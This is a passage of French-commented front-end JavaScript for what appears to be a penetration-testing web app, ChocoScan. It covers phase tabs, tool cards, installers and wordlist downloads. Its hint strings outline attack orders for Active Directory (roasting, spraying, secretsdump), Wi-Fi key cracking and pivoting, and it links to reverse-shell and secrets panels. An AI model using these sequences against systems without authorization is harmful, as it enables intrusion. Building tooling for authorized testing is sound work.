      await loadWorkspaces(f.get("name"));
    } catch (e) { toast(e.message, true); }
  };
}

// ── Mascotte Noctali shiny (une pose dédiée par onglet) ───────────────────────
const NOCTALI = {
  dashboard: { img: "/static/noctali/dashboard.webp" },
  osint: { img: "/static/noctali/osint.webp" },
  recon: { img: "/static/noctali/recon.webp" },
  enum: { img: "/static/noctali/enum.webp" },
  ad: { img: "/static/noctali/ad.webp" },
  exploits: { img: "/static/noctali/exploits.webp" },
  access: { img: "/static/noctali/access.webp" },
  pivot: { img: "/static/noctali/pivot.webp" },
  post: { img: "/static/noctali/post.webp" },
  wifi: { img: "/static/noctali/wifi.webp" },
  cloud: { img: "/static/noctali/cloud.webp" },
  creds: { img: "/static/noctali/creds.webp" },
  notes: { img: "/static/noctali/notes.webp" },
  journal: { img: "/static/noctali/journal.webp" },
  workspace: { img: "/static/noctali/workspace.webp" },
};

function noctaliFor(phaseId) {
  return NOCTALI[phaseId] || NOCTALI.dashboard;
}

function visiblePhases() {
  const shown = S.reg
    ? Object.fromEntries(Object.entries(S.reg.phases).filter(([id]) => !["ad", "wifi"].includes(id) || (S.state && S.state.mode !== "bounty")))
    : {};
  const credsCount = S.state && S.state.creds && S.state.creds.length ? ` (${S.state.creds.length})` : "";
  const hasFlag = S.state && (S.state.journal || []).some((e) => e.kind === "flag") ? " 🏁" : "";
  return {
    dashboard: "Tableau de bord",
    ...shown,
    creds: `Identifiants${credsCount}`,
    notes: "Pense-bête",
    journal: `Journal & writeup${hasFlag}`,
    workspace: "Workspace & rapport",
  };
}

function noctaliGalleryDialog() {
  const phases = S.state ? visiblePhases() : {
    dashboard: "Tableau de bord",
    ...(S.reg ? S.reg.phases : {}),
    creds: "Identifiants",
    notes: "Pense-bête",
    journal: "Journal & writeup",
    workspace: "Workspace & rapport",
  };
  $("#noctali-body").replaceChildren(
    h("div", { class: "noctali-gallery" }, Object.entries(phases).map(([id, label]) => {
      const m = noctaliFor(id);
      return h("button", {
        type: "button",
        class: "noctali-card" + (S.state && id === S.phase ? " active" : ""),
        onclick: () => {
          $("#dlg-noctali").close();
          if (S.state) { S.phase = id; render(); }
        },
      },
        h("img", { src: m.img, alt: `Noctali shiny — ${label}`, loading: "lazy" }),
        h("strong", {}, label));
    })));
  if (!$("#dlg-noctali").open) $("#dlg-noctali").showModal();
}

// ── Saisie en cours ───────────────────────────────────────────────────────────
// Un onglet est redessiné en entier quand le serveur annonce du nouveau (job fini…). Les champs que
// l'utilisateur a modifiés sans les enregistrer sont relevés avant, puis remis dans les nouveaux.
// Un redessin demandé par l'utilisateur (enregistrer, ajouter, annuler) ne garde rien.
const DRAFT = { pending: [], focus: null };
const FIELDS = "textarea, select, input:not([type=checkbox], [type=radio], [type=file])";

// De quoi retrouver un champ après le redessin : son panneau, sa ligne et son libellé, sans les compteurs
function keyedFields() {
  const seen = new Map();
  return [...$("#extra").querySelectorAll(FIELDS)].map((el) => {
    const text = (sel) => (el.closest(sel)?.textContent || "");
    const title = (el.closest(".panel")?.querySelector("h3")?.textContent || "").replace(/\d+/g, "");
    const base = [title, text("tr, li"), text("label"), el.tagName, el.type, el.placeholder || ""].join("|");
    const n = seen.get(base) || 0;
    seen.set(base, n + 1);
    return { el, key: `${base}|${n}` };
  });
}

function captureDrafts() {
  const found = keyedFields();
  // Un champ pas encore réaffiché (panneau en cours de chargement) reste en attente
  const kept = DRAFT.pending.filter((d) => !found.some((f) => f.key === d.key));
  DRAFT.pending = [...kept, ...found.filter(({ el }) => el._base !== undefined && el.value !== el._base && !("kept" in el.dataset))
    .map(({ el, key }) => ({ key, value: el.value }))];
  const cur = found.find(({ el }) => el === document.activeElement);
  if (cur) DRAFT.focus = { key: cur.key, start: cur.el.selectionStart, end: cur.el.selectionEnd };
}

// Note la valeur d'origine des nouveaux champs, et leur rend la saisie en attente
function settleFields() {
  if (!DRAFT.pending.length && !DRAFT.focus && [...$("#extra").querySelectorAll(FIELDS)].every((el) => el._base !== undefined)) return;
  const restore = (wanted) => {
    for (const { el, key } of keyedFields()) {
      if (el._base === undefined) el._base = el.value;
      const i = DRAFT.pending.findIndex((d) => d.key === key);
      if (i < 0 || (el.tagName === "SELECT") !== wanted) continue;
      const [d] = DRAFT.pending.splice(i, 1);
      if (el.value === d.value) continue;
      el.value = d.value;
      el.dispatchEvent(new Event("input", { bubbles: true }));
    }
  };
  restore(true);                                 // les listes d'abord : leur choix peut changer un autre champ
  restore(false);
  const f = DRAFT.focus && keyedFields().find(({ key }) => key === DRAFT.focus.key);
  if (!f) return;
  if (document.activeElement === document.body) {
    f.el.focus({ preventScroll: true });
    if (DRAFT.focus.start != null) f.el.setSelectionRange(DRAFT.focus.start, DRAFT.focus.end);
  }
  DRAFT.focus = null;
}
// Plusieurs panneaux n'affichent leurs champs qu'après une requête
new MutationObserver(settleFields).observe($("#extra"), { childList: true, subtree: true });

// ── Rendu des phases ──────────────────────────────────────────────────────────
function render({ keep = false } = {}) {
  if (!S.state) return;                          // cible en cours de chargement
  if (keep) captureDrafts(); else { DRAFT.pending = []; DRAFT.focus = null; }
  // Les onglets Active Directory et Wi-Fi n'ont pas de sens en bug bounty (applis web publiques)
  const shown = Object.fromEntries(Object.entries(S.reg.phases).filter(([id]) => !["ad", "wifi"].includes(id) || S.state.mode !== "bounty"));
  if (!(S.phase in shown) && S.phase in S.reg.phases) S.phase = "dashboard";
  const phases = visiblePhases();
  $("#tabs").replaceChildren(...Object.entries(phases).map(([id, label]) => {
    const m = noctaliFor(id);
    return h("button", {
      class: id === S.phase ? "tab active" : "tab",
      "data-phase": id,
      onclick: () => { S.phase = id; render(); },
    },
      h("img", { class: "tab-noctali", src: m.img, alt: `Noctali shiny — ${label}` }),
      h("strong", { class: "tab-title" }, label));
  }));

  const curMascot = noctaliFor(S.phase);
  const brandImg = $("#brand-mascot");
  if (brandImg) {
    brandImg.src = curMascot.img;
    brandImg.title = "Voir toutes les poses de Noctali shiny";
  }

  // Bug bounty : dans l'onglet Cloud, seulement les outils sans identifiants (🌐)
  const tools = S.reg.tools.filter((t) => t.phase === S.phase
    && !(S.state.mode === "bounty" && ((t.access && t.access.id !== "anon") || t.nobounty)));
  $("#tool-grid").replaceChildren(...tools.filter((t) => t.installed).map(toolCard));
  $("#tool-more").replaceChildren(...(SPECIAL.has(S.phase) ? [] : [absentTools(tools),
    h("button", { class: "ghost small add-tool", onclick: () => toolDialog({ phase: S.phase }) }, "+ Ajouter un outil")].filter(Boolean)));
  $("#phase-actions").replaceChildren();
  $("#extra").replaceChildren();

  if (S.phase === "recon" && S.state.mode === "bounty" && !S.state.subdomains.length)
    $("#phase-actions").append(h("p", { class: "hint" }, "Bug bounty : commence par « Recon bug bounty » (subfinder, httpx, gau, katana). Elle ne scanne pas les ports et ne lance aucun test de vulnérabilité."));
  else if (S.phase === "recon" && S.state.mode !== "bounty" && !S.state.services.length)
    $("#phase-actions").append(h("p", { class: "hint" }, "Commence par « Recon complète » : nmap, puis ffuf et WhatWeb sur chaque URL trouvée, puis searchsploit. Ou lance les outils un par un en dessous."));
  const wlMissing = !SPECIAL.has(S.phase) ? phaseMissingWordlists(S.phase) : [];
  if (wlMissing.length)
    $("#phase-actions").append(h("p", { class: "hint inst-hint" },
      `Wordlist absente de ta machine : ${wlMissing.map((w) => w.label).join(", ")} (utilisée par ${[...new Set(wlMissing.flatMap((w) => w.tools))].join(", ")}). `,
      h("button", { class: "small", onclick: () => wordlistDialog(wlMissing.map((w) => w.id)) }, "⬇ Télécharger")));
  const pbs = S.reg.playbooks.filter((p) => p.phase === S.phase)
    .sort((x, y) => S.state.mode === "bounty" ? (y.id === "recon-bugbounty") - (x.id === "recon-bugbounty") : 0);
  if (pbs.length) $("#phase-actions").append(h("div", { class: "pb-grid" }, pbs.map(playbookCard)));
  if (pbs.length && QUIET.has(S.state.mode))
    $("#phase-actions").append(h("p", { class: "muted small" }, `${MODE_BTN[S.state.mode]} : les playbooks tournent lentement et sautent les outils bruyants (nmap vuln, nikto, hydra…).`));
  if (S.phase === "exploits") $("#extra").append(findingsBlock(["manuel", "nuclei", "cve", "searchsploit", "nmap"]), accessPlanPanel(), exploitsPanel(),
    foldPanel("placard", "🗄️ Placard à CVE", "Chercher un PoC sur GitHub, ou ranger le tien", placardPanel),
    foldPanel("scripts", "🧪 Atelier Scripts / PoC", "Écrire, modifier et lancer un script", scriptsBlock));
  const nCve = S.state.findings.filter((f) => f.source === "cve" && (f.confidence === "probable" || f.confidence === "confirmé")).length;
  if (S.phase === "recon" && nCve)
    $("#phase-actions").append(h("p", { class: "hint" }, `${nCve} CVE probable(s) ou confirmée(s) sur les versions détectées. `,
      h("a", { href: "#", onclick: (e) => { e.preventDefault(); S.phase = "exploits"; render(); } }, "Voir dans Recherche d'exploits")));
  if (S.phase === "recon") $("#extra").append(findingsBlock(["takeover", "httpx", "urls", "ffuf", "gobuster", "feroxbuster", "nikto", "nmap"]));
  if (S.phase === "enum" && S.state.mode === "bounty") $("#extra").append(abPanel());
  if (S.phase === "enum" && S.state.findings.some((f) => ["ab", "verif", "upload", "graphql", "js", "arjun", "snmp", "nfs", "mongo", "rsync", "ssrf", "docker", "kubelet", "k8s", "etcd"].includes(f.source)))
    $("#extra").append(findingsBlock(["manuel", "ab", "verif", "upload", "graphql", "js", "arjun", "snmp", "nfs", "mongo", "rsync", "ssrf", "docker", "kubelet", "k8s", "etcd"]));
  if (S.phase === "ad") {
    $("#phase-actions").prepend(foldHint("ad", "💡 Dans quel ordre attaquer un domaine",
      "Dans l'ordre d'une attaque : d'abord sans compte (domaine, utilisateurs, AS-REP roasting, spraying), puis avec un compte "
      + "(onglet Identifiants : NetExec LDAP, BloodHound, Kerberoasting, ADCS, délégations, ACL), enfin secretsdump une fois admin du domaine."
      + (S.state.domain ? "" : " Renseigne d'abord le domaine (ex : corp.local) : « LDAP contextes » le trouve sans compte.")));
    $("#extra").append(...[questsOn() ? questsBlock() : null, clockBlock(), kerberosBlock(),
      foldPanel("ad-aussi", "Aussi utiles pour l'AD", "SMB, NetExec, Evil-WinRM et Hashcat, sans changer d'onglet", adAlsoBlock),
      findingsBlock(["adcs", "ad"])].filter(Boolean));
  }
  if (S.phase === "wifi") {
    $("#phase-actions").prepend(foldHint("wifi", "💡 Dans quel ordre s'y prendre en Wi-Fi",
      "Dans l'ordre : libère la carte et passe-la en mode moniteur, liste les réseaux, ajoute au scope ceux que tu as le droit "
      + "de tester, vise-en un, capture (handshake ou PMKID) ou teste le WPS, casse la clé, connecte-toi, puis crée une cible pour le réseau. "
      + "Les outils refusent tout réseau hors scope et toute désauthentification en broadcast."));
    $("#extra").append(wifiBlock());
  }
  if (S.phase === "osint") {
    $("#phase-actions").prepend(foldHint("osint", "💡 Dans quel ordre faire l'OSINT",
      "Avant la recon : l'organisation en sources ouvertes, sans rien envoyer au client. Déclare ses domaines et son organisation GitHub, "
      + "récolte les adresses (theHarvester), déduis le format des identifiants et remplis la liste d'utilisateurs (kerbrute, spraying), "
      + "vérifie si son domaine peut être usurpé par e-mail, puis cherche des secrets dans ses dépôts publics."));
    $("#extra").append(osintBlock());
  }
  if (S.phase === "cloud") {
    $("#phase-actions").prepend(foldHint("cloud", "💡 Dans quel ordre s'y prendre dans le cloud", S.state.mode === "bounty"
      ? "Bug bounty : seulement la recon sans identifiants (tenant Microsoft 365, buckets publics). Ajoute au scope cloud le domaine ou le mot-clé du programme, et vérifie que le programme accepte les buckets."
      : "Dans l'ordre : déclare le scope cloud, fais la recon sans compte (tenant, buckets publics), puis avec les identifiants fournis "
        + "ou trouvés : « Qui suis-je » d'abord (il vérifie que le compte est bien dans le scope), puis Prowler, Pacu, AzureHound et ROADrecon."));
    $("#extra").append(cloudBlock());
  }
  if (S.phase === "access") $("#extra").append(
    foldPanel("revshell", "Reverse shells", "Payload, listener et commande à coller", revshellBlock, true),
    foldPanel("secrets", "Secrets de l'environnement", "Variables, fichiers de config et bases SQLite, après un shell", secretsBlock),
    foldPanel("loot", "Rapatrier un fichier", "De la cible vers ta machine, par la console", lootBlock));
  if (S.phase === "post") $("#extra").append(...(questsOn() ? [questsBlock()] : []),
    foldPanel("privesc", "🪜 Triage PrivEsc (Linux & Windows)", "Classer la sortie de sudo -l, linpeas, winPEAS…", privescTriageBlock, true),
    foldPanel("filehub", "📦 Hub de transfert de fichiers", "Servir tes outils à la cible en HTTP ou SMB", fileHubBlock));
  if (S.phase === "enum" && questsOn()) $("#extra").append(questsBlock());
  if (S.phase === "pivot") {
    $("#phase-actions").prepend(foldHint("pivot", "💡 Dans quel ordre monter un pivot",
      "Dans l'ordre : obtiens un shell sur la machine qui voit le réseau interne, cartographie ce qu'elle voit "
      + "(« Réseau interne vu depuis la cible »), monte un tunnel avec un des outils ci-dessous, choisis-le dans « Tunnel », "
      + "puis coche le routage : scan, Repeater et vérification des CVE sortiront par le pivot."));
    $("#extra").append(pivotBlock());
  }
  if (S.phase === "workspace") $("#extra").append(workspaceBlock());
  if (S.phase === "dashboard") $("#extra").append(dashboardBlock());
  if (S.phase === "creds") $("#extra").append(credsBlock());
  if (S.phase === "notes") $("#extra").append(notesBlock());
  if (S.phase === "journal") $("#extra").append(journalBlock());
  settleFields();
}

function toolCard(t) {
  const badges = [
    t.custom ? h("span", { class: "badge mine" }, "perso") : null,
    t.root ? h("span", { class: "badge warn" }, "root") : null,
    t.noisy ? h("span", { class: "badge noisy", title: "Bruyant : confirmation en mode réel et bug bounty" }, "bruyant") : null,
    ...(t.hardware || []).map((hw) => h("span", { class: `badge hw hw-${hw.id}`, title: HW_HELP[hw.id] || "" }, hw.label)),
    t.access ? h("span", { class: `badge access access-${t.access.id}`, title: ACCESS_HELP[t.access.id] || "" }, t.access.label) : null,
    t.installed || (t.install_methods || []).length ? null : h("span", { class: "badge" }, `${t.needs} absent`),
    t.via_wsl ? h("span", { class: "badge", title: "Pas de version Windows : ChocoScan le lance dans Kali (WSL2)" }, "via Kali") : null].filter(Boolean);
  return h("div", { class: "card tool" + (t.installed ? "" : " missing") },
    h("div", { class: "card-head" }, h("strong", {}, t.name),
      t.custom ? h("button", { class: "ghost small", title: "Modifier", onclick: () => toolDialog(t) }, "✎") : null,
      t.custom ? h("button", { class: "ghost small", title: "Supprimer", onclick: () => deleteTool(t) }, "✕") : null,
      t.installed || !(t.install_methods || []).length
        ? h("button", { class: "small", onclick: () => runDialog(t), disabled: !t.installed }, "Lancer")
        : h("button", { class: "small install", title: `Installer ${t.needs}`,
          onclick: () => installDialog(missingTools().filter((x) => x.needs === t.needs)) }, "Installer")),
    badges.length ? h("div", { class: "badges" }, badges) : null,
    h("p", { class: "muted small clamp", title: t.help }, t.help));    // en entier au survol et dans la fenêtre de lancement
}

/** Outils de la phase absents de la machine : repliés, sauf si aucun outil n'est installé. */
function absentTools(tools) {
  const absent = tools.filter((t) => !t.installed);
  if (!absent.length) return null;
  const names = [...new Set(absent.map((t) => t.needs))];
  const all = missingTools();
  return fold(`absents-${S.phase}`, [h("strong", {}, `${absent.length} outil(s) absent(s) de ta machine`),
    h("span", { class: "muted small" }, names.slice(0, 6).join(", ") + (names.length > 6 ? "…" : ""))],
  () => [all.length ? h("button", { class: "small", onclick: () => installDialog(all) }, "Installer ce qui manque") : null,
    h("div", { class: "grid" }, absent.map(toolCard))], { open: absent.length === tools.length, cls: "absent" });
}

async function reloadTools() { S.reg = await api("/api/tools"); render({ keep: true }); }

// ── Installer les outils absents ──────────────────────────────────────────────
const missingTools = () => S.reg.tools.filter((t) => !t.installed && (t.install_methods || []).length);

const INST = { ids: new Set() };          // outils affichés dans la fenêtre d'installation

function installDialog(tools, keep = false) {
  INST.ids = new Set(tools.map((t) => t.id));
  const dlg = $("#dlg-install");
  // Un binaire peut servir à plusieurs outils (nmap -> 4 boutons) : on regroupe
  const bins = new Map();
  for (const t of tools) {
    if (!bins.has(t.needs)) bins.set(t.needs, { needs: t.needs, tool: t, users: [] });
    bins.get(t.needs).users.push(t.name);
  }
  const all = [...bins.values()];
  const win = S.reg.platform?.os === "windows", wsl = S.reg.platform?.wsl || {};
  const batch = S.reg.apt_batch;            // calculé par le serveur : sans les paquets que apt ne connaît pas ici
  const needsApt = all.some((b) => b.tool.install_methods.some((m) => m.kind === "apt"));
  const aptBlock = (title, b, what) => h("div", { class: "panel inst-apt" }, h("strong", {}, title),
    h("div", { class: "n-body" }, h("code", {}, b.command),
      h("button", { class: "ghost small", onclick: () => copy(b.command) }, "Copier"),
      b.run ? h("button", { class: "small", onclick: () => runAptInstall(what) }, "Installer") : null),
    (b.skipped || []).length ? h("p", { class: "muted small" }, `Laissés de côté, car absents des dépôts de ta distribution : ${b.skipped.join(", ")}. Une autre méthode est proposée plus bas quand elle existe.`) : null);
  const prereq = Object.entries(S.reg.prereq || {}).filter(([kind, p]) => all.some((b) => b.tool.install_methods.some((m) => m.missing === kind))
    && !(all.length > 1 && batch && p.packages.every((x) => batch.packages.includes(x))));       // déjà dans la commande groupée
  if (!keep) { $("#inst-log").hidden = true; $("#inst-log").textContent = ""; $("#inst-status").textContent = ""; }

  const methodRow = (b, m) => h("div", { class: "method" + (m.available ? "" : " off") },
    h("div", { class: "grow" }, h("strong", {}, m.label),
      m.sudo && m.available ? h("span", { class: "muted small" }, win ? "  · ou à coller dans PowerShell" : m.run ? "  · ton système demandera l'autorisation" : "  · à coller dans ton terminal (sudo)") : null,
      m.reason ? h("span", { class: "muted small" }, `  · ${m.reason}`) : null,
      m.command && (m.available || m.kind !== "apt") ? h("pre", { class: "preview" }, m.command) : null),
    m.kind === "web" ? h("a", { href: m.package, target: "_blank", rel: "noreferrer" }, "Ouvrir ↗") : null,
    m.sudo && m.available ? h("button", { class: "ghost small", onclick: () => copy(m.command) }, "Copier") : null,
    m.run || (!m.sudo && m.kind !== "web") ? h("button", { class: "small", disabled: !m.run, onclick: () => runToolInstall(b.tool, m) }, "Installer") : null);

  const blocks = all.map((b) => h("div", { class: "inst-bin" },
    h("div", { class: "card-head" }, h("strong", {}, b.needs), h("span", { class: "muted small" }, `pour ${b.users.join(", ")}`)),
    // Liste complète : la ligne apt seulement si c'est le seul moyen (le reste est dans « Tout en une commande »)
    ...b.tool.install_methods.filter((m) => all.length === 1 || !m.sudo || (m.available && !b.tool.install_methods.some((x) => !x.sudo && x.run)))
      .map((m) => methodRow(b, m)),
    b.tool.install_methods.some((m) => m.available || (S.reg.prereq || {})[m.missing]) ? null : h("p", { class: "muted small" }, "Rien d'installable directement sur cette distribution : installe-le à la main, puis « J'ai installé, revérifier ».")));

  $("#inst-body").replaceChildren(...[
    h("h3", {}, all.length === 1 ? `Installer ${all[0].needs}` : `Installer les ${all.length} outils absents`),
    win ? h("p", { class: "muted small" }, "winget, pipx, go et les releases GitHub s'installent ici sous Windows. ",
      "Les outils sans version Windows s'installent dans Kali (WSL2) : ChocoScan les y lance ensuite tout seul.")
      : h("p", { class: "muted small" }, "pipx, go, gem et les dépôts GitHub s'installent ici, sans sudo, dans ton dossier personnel. ",
      "Un paquet apt demande les droits admin : ton système ouvre sa propre fenêtre de mot de passe, ou tu copies la commande dans ton terminal. ChocoScan ne lance jamais sudo."),
    win && !wsl.installed && needsApt ? h("div", { class: "panel inst-apt" },
      h("strong", {}, "D'abord, installer Kali dans WSL2 (une seule fois)"),
      h("p", { class: "muted small" }, "Dans PowerShell en administrateur, puis redémarre Windows et ouvre Kali une fois pour créer ton utilisateur :"),
      h("div", { class: "n-body" }, h("code", {}, wsl.install_cmd), h("button", { class: "ghost small", onclick: () => copy(wsl.install_cmd) }, "Copier"))) : null,
    all.length > 1 && batch ? aptBlock(`Tout en une commande (${win ? "Kali dans WSL2, PowerShell" : S.reg.apt ? "Kali / Debian" : "nom des paquets Debian"})`, batch, "all") : null,
    ...prereq.map(([kind, b]) => aptBlock(`D'abord ${kind}, qui installe les autres`, b, kind)),
    ...(all.length > 1 ? [h("p", { class: "muted small" }, "Ou un par un, sans sudo quand c'est possible :")] : []),
    ...blocks,
    h("div", { class: "row left" }, h("button", { class: "ghost", onclick: recheckTools }, "J'ai installé, revérifier")),
  ].filter(Boolean));
  if (!dlg.open) dlg.showModal();
}

async function recheckTools() {
  const before = new Set(S.reg.tools.filter((t) => t.installed).map((t) => t.id));
  S.reg = await api("/api/tools?fresh=1"); render({ keep: true });
  const now = S.reg.tools.filter((t) => t.installed && !before.has(t.id)).map((t) => t.needs);
  const left = missingTools();
  $("#inst-status").textContent = now.length ? `✓ Installé : ${[...new Set(now)].join(", ")}` : "Rien de nouveau : vérifie que le binaire est dans ton PATH.";
  if (!left.length) { toast("Tous les outils sont installés"); return $("#dlg-install").close(); }
  // pipx vient d'arriver : les boutons qui l'attendaient doivent s'activer, sans perdre la sortie affichée
  const mine = left.filter((t) => INST.ids.has(t.id));
  if (mine.length && $("#dlg-install").open && $("#inst-body .inst-bin")) installDialog(mine, true);
}

// ── Wordlists : choix dans la fenêtre de lancement, téléchargement ────────────
const WL = { data: null };
const WL_VARS = { wordlist_dirs: "dirs", wordlist_vhosts: "vhosts", wordlist_users: "users", wordlist_passwords: "passwords" };
const fmtSize = (n) => n >= 1e6 ? `${(n / 1e6).toFixed(1).replace(".", ",")} Mo` : n >= 1000 ? `${Math.round(n / 1000)} Ko` : `${n} o`;

async function loadWordlists() {
  try { WL.data = await api("/api/wordlists"); } catch { WL.data = null; }
  return WL.data;
}

// Wordlists par défaut absentes, utilisées par les outils installés de la phase
function phaseMissingWordlists(phase) {
  if (!WL.data || !S.state) return [];
  const out = new Map();
  for (const t of S.reg.tools.filter((x) => x.phase === phase && x.installed && !x.via_wsl)) {
    for (const v of t.variables.filter((x) => WL_VARS[x])) {
      if (v === "wordlist_users" && S.state.user_count && t.id !== "kerbrute-users") continue;   // users.txt de la cible
      const d = WL.data.variables[v];
      if (!d || d.present || !d.id) continue;
      const it = WL.data.items.find((x) => x.id === d.id);
      if (!out.has(d.id)) out.set(d.id, { id: d.id, label: it ? it.label : d.id, tools: [] });
      out.get(d.id).tools.push(t.name);
    }
  }
  return [...out.values()];
}

// Champ wordlist : le chemin, une liste des wordlists connues et un bouton ⬇ si elle manque
function wordlistField(v, input, onChange) {
  const kind = WL_VARS[v];
  const items = WL.data ? WL.data.items.filter((x) => x.kind === kind) : [];
  const hint = h("div", { class: "wl-hint muted small" });
  const log = h("pre", { class: "install-log", hidden: true });
  const pick = h("select", { class: "wl-pick", title: "Choisir une wordlist connue" });
  const find = (val) => items.find((x) => x.path === val) || items.find((x) => val && val.replace(/\\/g, "/").split("/").pop() === x.file);
  const draw = () => {
    const cur = find(input.value);
    const own = v === "wordlist_users" && S.state.user_count ? [h("option", { value: S.state.users_file, selected: input.value === S.state.users_file },
      `users.txt de la cible (${S.state.user_count})`)]
      : v === "wordlist_passwords" && S.state.osint_password_count ? [h("option", { value: S.state.osint_passwords_file, selected: input.value === S.state.osint_passwords_file },
      `Mots de passe sur mesure (${S.state.osint_password_count})`)] : [];
    const ownValue = v === "wordlist_users" ? S.state.users_file : S.state.osint_passwords_file;
    const present = items.filter((x) => x.present), absent = items.filter((x) => !x.present);
    pick.replaceChildren(h("option", { value: "" }, cur || own.length && input.value === ownValue ? "Changer de liste…" : "Autre fichier (chemin à la main)"),
      ...own,
      present.length ? h("optgroup", { label: "Sur ta machine" }, present.map((x) => h("option", { value: x.path, selected: cur && cur.id === x.id && cur.present },
        `${x.label} · ${x.desc}`))) : "",
      absent.length ? h("optgroup", { label: "À télécharger (sans sudo)" }, absent.map((x) => h("option", { value: `dl:${x.id}`, selected: cur && cur.id === x.id && !cur.present },
        `⬇ ${x.label} · ${fmtSize(x.size)} · ${x.desc}`))) : "");
    if (cur && !cur.present) {
      hint.className = "wl-hint warn-text small";
      hint.replaceChildren(`${cur.label} n'est pas sur ta machine. `,
        h("button", { type: "button", class: "small", onclick: () => fetchOne(cur) }, cur.gz ? "Décompresser (déjà là en .gz)" : `⬇ Télécharger (${fmtSize(cur.size)})`));
    } else if (cur) {
      hint.className = "wl-hint muted small"; hint.textContent = `✓ ${cur.desc}`;
    } else hint.replaceChildren();
  };
  const fetchOne = async (it) => {
    try {
      const job = await api("/api/wordlists/download", { method: "POST", body: { ids: [it.id] } });
      hint.textContent = `Téléchargement de ${it.label}…`;
      field.classList.add("wl-busy"); onChange();      // « Lancer » grisé tant que la liste n'est pas là
      await trackInstall(job, log, async (j) => {
        field.classList.remove("wl-busy");
        await loadWordlists();
        const fresh = WL.data && WL.data.items.find((x) => x.id === it.id);
        if (j.status === "done" && fresh && fresh.present) {
          items.splice(0, items.length, ...WL.data.items.filter((x) => x.kind === kind));
          input.value = fresh.path; log.hidden = true; toast(`${it.label} téléchargée`);
          S.reg = await api("/api/tools"); render({ keep: true }); onChange();
          draw();
        } else {
          draw();       // avant le message d'échec : sinon draw() l'efface aussitôt
          hint.className = "wl-hint warn-text small";
          hint.replaceChildren(`Échec du téléchargement : regarde la sortie ci-dessous (${exitText(j)}). `,
            h("button", { type: "button", class: "small", onclick: () => fetchOne(it) }, "Réessayer"));
          onChange();
        }
      });
    } catch (e) { toast(e.message, true); }
  };
  pick.onchange = () => {
    const val = pick.value;
    if (val.startsWith("dl:")) { const it = items.find((x) => x.id === val.slice(3)); const dir = WL.data.dir; input.value = dir + (dir.includes("\\") ? "\\" : "/") + it.file; draw(); onChange(); fetchOne(it); return; }
    if (val) input.value = val;
    else { input.focus(); input.select(); }
    draw(); onChange();
  };
  input.addEventListener("input", draw);
  draw();
  const all = h("button", { type: "button", class: "ghost small", title: "Toutes les wordlists : où elles sont, télécharger les autres",
    onclick: async () => { await wordlistDialog(); $("#dlg-install").addEventListener("close", async () => { await loadWordlists();
      items.splice(0, items.length, ...(WL.data ? WL.data.items.filter((x) => x.kind === kind) : [])); draw(); onChange(); }, { once: true }); } }, "📚");
  const field = h("div", { class: "wl-field" }, h("div", { class: "row left" }, input, pick, all), hint, log);
  return field;
}

async function wordlistDialog(focus = []) {
  const dlg = $("#dlg-install");
  if (!await loadWordlists()) { toast("Impossible de lire les wordlists", true); return; }
  const d = WL.data;
  $("#inst-log").hidden = true; $("#inst-log").textContent = ""; $("#inst-status").textContent = "";
  const want = new Set(focus);
  const missingDefaults = Object.values(d.variables).filter((x) => x.id && !x.present).map((x) => x.id);
  const start = async (ids) => {
    try {
      const job = await api("/api/wordlists/download", { method: "POST", body: { ids } });
      $("#inst-status").textContent = "Téléchargement…";
      await trackInstall(job, $("#inst-log"), async (j) => {
        S.reg = await api("/api/tools");
        const log = $("#inst-log"), output = log.textContent;
        await wordlistDialog();            // redessine la fenêtre, et vide la sortie
        if (j.status !== "done") { log.hidden = false; log.textContent = output; }
        $("#inst-status").textContent = j.status === "done" ? "✓ Téléchargé" : `Échec (${exitText(j)}) : regarde la sortie`;
        render({ keep: true });
      });
    } catch (e) { toast(e.message, true); }
  };
  const row = (it) => h("div", { class: "method" + (want.has(it.id) ? " focus" : "") },
    h("div", { class: "grow" }, h("strong", {}, it.label), h("span", { class: "muted small" }, `  · ${fmtSize(it.size)}`),
      h("div", { class: "muted small" }, it.desc),
      it.present ? h("code", { class: "small" }, it.path) : null),
    it.present ? h("span", { class: "badge ok" }, "✓ sur ta machine")
      : h("button", { class: "small", onclick: () => start([it.id]) }, it.gz ? "Décompresser" : "⬇ Télécharger"));
  $("#inst-body").replaceChildren(...[
    h("h3", {}, "📚 Wordlists"),
    h("p", { class: "muted small" }, "Les listes de SecLists, rockyou et jsmith se téléchargent dans ",
      h("code", {}, d.dir), ", sans sudo. Une liste téléchargée remplace toute seule celle par défaut quand elle manque. ",
      "Choisis la liste de chaque lancement dans le champ Wordlist de la fenêtre « Lancer »."),
    missingDefaults.length ? h("div", { class: "panel inst-apt" },
      h("strong", {}, `${missingDefaults.length} liste(s) par défaut absente(s)`),
      h("div", { class: "row left" }, h("button", { onclick: () => start(missingDefaults) }, "⬇ Télécharger les listes par défaut"),
        h("span", { class: "muted small" }, missingDefaults.map((id) => d.items.find((x) => x.id === id)?.label || id).join(", ")))) : null,
    ...Object.entries(d.kinds).map(([kind, label]) => h("div", { class: "inst-bin" },
      h("div", { class: "card-head" }, h("strong", {}, label)),
      ...d.items.filter((x) => x.kind === kind).map(row))),
    h("p", { class: "muted small" }, "En terminal : ", h("code", {}, "chocoscan wordlists"), " et ", h("code", {}, "chocoscan wordlists --download defaut"), "."),
  ].filter(Boolean));
  if (!dlg.open) dlg.showModal();
}

// ── Suivi des installations (outils, wordlists) ───────────────────────────────
const INSTALLS = new Map();          // job -> { log, done } : plusieurs peuvent tourner à la fois

async function trackInstall(job, log, done) {
  log.hidden = false; log.textContent = `$ ${job.command}\n`;
  INSTALLS.set(job.id, { log, done });
  await syncInstalls(job.id);        // une installation très courte peut être finie avant la réponse
}

// La fin d'une installation a pu passer sans être vue (connexion coupée) : on la demande au serveur
async function syncInstalls(only) {
  for (const [id, it] of INSTALLS) {
    if (only && id !== only) continue;
    try {
      const r = await api(`/api/install/jobs/${id}`);
      if (r.job.status === "running" || !INSTALLS.has(id)) continue;
      it.log.textContent = r.log;
      await finishInstall(r.job);
    } catch { /* serveur injoignable : la prochaine reconnexion réessaie */ }
  }
}

async function finishInstall(job) {
  const it = INSTALLS.get(job.id);
  if (!it) return;
  INSTALLS.delete(job.id);
  try { await it.done(job); } catch (e) { toast(e.message, true); }
}
// ── Fin du suivi ──────────────────────────────────────────────────────────────

async function runToolInstall(tool, m) {
  try {
    const job = await api(`/api/tools/${tool.id}/install`, { method: "POST", body: { kind: m.kind } });
    $("#inst-status").textContent = `Installation de ${tool.needs}…`;
    await trackInstall(job, $("#inst-log"), async (j) => {
      await recheckTools();
      $("#inst-status").textContent = j.status === "done"
